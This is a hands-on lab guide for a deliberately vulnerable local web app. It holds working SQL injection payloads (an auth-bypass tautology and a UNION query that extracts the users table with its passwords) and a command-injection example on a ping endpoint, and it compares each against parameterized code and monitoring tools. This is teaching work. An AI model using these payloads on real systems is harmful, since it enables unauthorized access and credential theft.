# Guided Experiments - QA Tracker

Hands-on lab for the deliberately vulnerable `qa-security-poc`. Every payload below was executed against the running app and the observed result is recorded. Run the app first (`npm run dev`) and open <http://localhost:3000> to use the web forms.

> **VULNERABLE BY DESIGN - DO NOT DEPLOY.** Local training only. All "credentials" in the database are fake demo values.

## 0. Prepare

```powershell
npm run seed          # idempotent: recreates users/tickets/comments in qatracker
npm run dev           # leave this terminal running
npm run smoke         # second terminal: quick end-to-end check
```

The UI labels every field: **VULNERABLE** = request input is concatenated into SQL; **SAFE** = parameterized (`$1`, `$2`). The point of the lab is to type the SAME payload into both and compare.

## 1. SQL injection - authentication bypass (username vs password)

**Where:** Login card. Username = VULNERABLE, password = SAFE. `POST /api/login`.

| # | Username | Password | Expected result | Why |
| --- | --- | --- | --- | --- |
| 1a | `admin` | `admin123` | `200 {"ok":true,"user":{...admin...}}` | Normal login. |
| 1b | `' OR '1'='1' OR '1'='1` | `x` | `200 {"ok":true,...admin...}` | The OR tautology keeps `$1` bound, so the query returns the first user. **Auth bypass.** |
| 1c | `' OR '1'='1' --` | `x` | `500` | The `--` comments out the `$1` placeholder; node-postgres fails the bind (1 supplied vs 0 required). Injection can break a query as easily as bypass it. |
| 1d | `' OR '1'='1' OR '1'='1` | `x` in the **safe** login button | `401 {"ok":false}` | `/api/login-safe` parameterizes both fields; the payload is treated as a literal username. |

Equivalent curl:

```powershell
curl.exe -s -X POST http://localhost:3000/api/login -H "Content-Type: application/json" -d '{\"username\":\"'' OR ''1''=''1'' OR ''1''=''1\",\"password\":\"x\"}'
```

**Tool to watch:** Sentry. Step 1c produced `QA-SECURITY-POC-2` ("bind entrega 1 parámetros, pero la sentencia preparada requiere 0") - proof that a malformed injection becomes an operational error, not a silent failure.

## 2. SQL injection - data exfiltration via UNION (search field)

**Where:** "Search" box = VULNERABLE, `GET /api/tickets?search=`. The query is built as `AND title ILIKE '%<input>%'`.

2a. Tautology - dump every ticket:

```
' OR '1'='1
```

Expected: `200` with **8 rows** (all tickets), even though no title matches. Verified in smoke as `rows=8`.

2b. UNION - extract the `users` table through the ticket endpoint:

```
' UNION SELECT id, username, password, role, 'x', 1, now() FROM users --
```

Expected: `200` with ticket-shaped rows whose `title` is `admin`/`qa1`/`dev1` and whose `description` is the fake password (`admin123`/`qa123`/`dev123`). This worked and is the most visual demonstration in the lab.

Why the odd column list: `tickets` has 7 columns with types `(int, text, text, text, text, int, timestamptz)`. `UNION` requires the same count **and compatible types**, so the injected SELECT mirrors them: `id` (int), `username` (text), `password` (text), `role` (text), `'x'` (text), `1` (int), `now()` (timestamptz). A naive 7x-text payload fails with `UNION types ... cannot be matched` and lands in Sentry as QA-SECURITY-POC-3.

**Tool to watch:** CodeQL. On `main`, `js/sql-injection` points at the concatenation in `src/server.ts` (`sql += " AND title ILIKE '%" + String(search) + "%'"`). Compare with `/api/tickets-safe`, which CodeQL does **not** flag.

## 3. The fields that are NOT injectable

**Where:** Status dropdown (SAFE) and "Safe search" box (SAFE).

| Action | Payload | Result |
| --- | --- | --- |
| `GET /api/tickets?status=open` | normal | `200`, 4 rows |
| `GET /api/tickets?status=open' OR '1'='1` | injection | `200`, **0 rows** (parameterized `$1`, no match) |
| `GET /api/tickets-safe?search=' OR '1'='1` | same payload as step 2a | `200`, **0 rows** (literal ILIKE) |
| New ticket form / comment form | `' OR '1'='1` in title/body | `201`, row created with the literal text |

This is the core learning objective: **the vulnerability is in how the value reaches SQL, not in the value itself.** Same payload, different outcome.

## 4. Command injection (bonus SAST finding)

**Where:** `GET /ping?host=`. Uses `exec('ping -n 1 ' + host)`.

```powershell
curl.exe -s "http://localhost:3000/ping?host=127.0.0.1"
```

On Windows, `&` chains commands. Use a harmless payload such as `127.0.0.1 & echo LAB_OK` to see appended output. Do not run destructive commands.

**Tool to watch:** CodeQL `js/command-line-injection`. Also SigNoz: the `child_process.exec` path creates its own spans alongside the Express request span.

## 5. Error monitoring - Sentry

| Trigger | Expected |
| --- | --- |
| `GET /boom` | `500`, issue `QA-SECURITY-POC-1`: `Error: Demo error for Sentry`, readable stack with source context, environment `development`. |
| `GET /api/tickets/abc` | `500`, issue `QA-SECURITY-POC-4` (PostgreSQL integer-cast error). The route passes the non-numeric id to a parameterized query and forwards the error instead of swallowing it. |

Live check:

```powershell
sentry issue list mmiles/qa-security-poc --period 1h
sentry issue view QA-SECURITY-POC-1
```

Open <https://mmiles.sentry.io/issues/> and confirm the same events appear with request context (method, path, URL). Suggested exercise: resolve issue 1 from the UI, trigger `/boom` again, and watch it reappear as a new event.

## 6. Observability - SigNoz

Every request is traced via OTLP/HTTP (`src/tracing.ts`, service `qa-security-poc`).

1. Open <http://localhost:8080> (login `admin@poc.local` / `SignozPoc#2026`).
2. Go to **Traces** and filter `service.name = qa-security-poc`.
3. Trigger a slow request: `GET /api/reports/slow` (postgres `pg_sleep(2)`, returns `{"count":8}` after ~2s). Its span is visibly longer than `/health`.
4. Run step 2b and find the `pg.query:SELECT qatracker` span - the exfiltration is visible at runtime, not only in static analysis.
5. Verify from ClickHouse directly:

```powershell
wsl -d signoz-ubuntu -u root -- docker exec -i signoz-telemetrystore-clickhouse-0-0 clickhouse-client --query "SELECT name, count() c FROM signoz_traces.signoz_index_v3 WHERE serviceName='qa-security-poc' AND timestamp >= now() - INTERVAL 10 MINUTE GROUP BY name ORDER BY c DESC LIMIT 12"
```

Note the container name is `signoz-telemetrystore-clickhouse-0-0`; traces live in `signoz_traces.signoz_index_v3` (the legacy `signoz_spans` table stays empty).

## 7. Supply chain - Dependabot

The repo pins `lodash: 4.17.15` on purpose. Open <https://github.com/ArgTincho89/qa-security-poc/security/dependabot> and the PR list. Expected: an alert for the lodash pin plus six upgrade PRs. Do **not** merge the lodash PR - the vulnerable pin is the teaching artifact.

## 8. Workflow orchestration - Herdr

You are already running OpenCode inside Herdr. See [HERDR.md](HERDR.md) for concrete `hc` exercises: persistent terminals for server/smoke, a background helper agent, status reports via `hc send`, and customizing Herdr config files.

## Checklist (all verified on this machine)

| # | Experiment | Verified observation |
| --- | --- | --- |
| 1b | Login bypass | `200`, user `admin` returned |
| 1c | Login comment bind error | `500`, Sentry `QA-SECURITY-POC-2` |
| 2a | Tautology search | 8 rows |
| 2b | UNION exfiltration | fake `username`/`password` values in ticket rows |
| 3 | Safe status/safe search | 0 rows for injection payloads |
| 5 | `/boom`, `/api/tickets/abc` | Sentry `QA-SECURITY-POC-1` / `-4` |
| 6 | `/api/reports/slow` | ~2s span, `{"count":8}`; 17 spans in 10 min during the lab |
| 7 | Dependabot | lodash alert + 6 PRs |
